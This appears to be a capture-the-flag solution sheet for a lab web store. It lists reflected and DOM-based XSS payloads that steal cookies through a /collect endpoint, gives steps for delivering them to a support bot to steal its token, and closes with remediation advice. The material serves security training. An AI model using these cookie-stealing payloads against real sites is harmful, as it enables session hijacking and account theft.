# Solution — Washington Beach Store

## Reflected XSS (two contexts on /search?q=)
- Attribute break-out: `"><script>new Image().src='/collect?c='+encodeURIComponent(document.cookie)</script>`
- Script-string break-out: `";new Image().src='/collect?c='+encodeURIComponent(document.cookie);//`

## DOM XSS (homepage)
- `/#name=<img src=x onerror="new Image().src='/collect?c='+document.cookie">` → innerHTML sink.

## Delivery to the victim (Key 1 + Key 2)
1. Craft a `/search?q=<payload>` URL on host `store`.
2. POST it to `/share` ("Report a page").
3. The support bot opens it carrying `support_token=<FLAG>` and your payload exfiltrates the cookie to `/collect?c=...`.
4. `/collect` detects the flag → emits `impact.proven`. Submit the stolen token as the **Key 1** flag.

## Remediation
- Contextually output-encode all user input (HTML, attribute, JS). Never build `<script>` strings from input.
- Avoid `innerHTML` with untrusted data; set `textContent`.
- Add a strict Content-Security-Policy; mark session cookies `HttpOnly`.
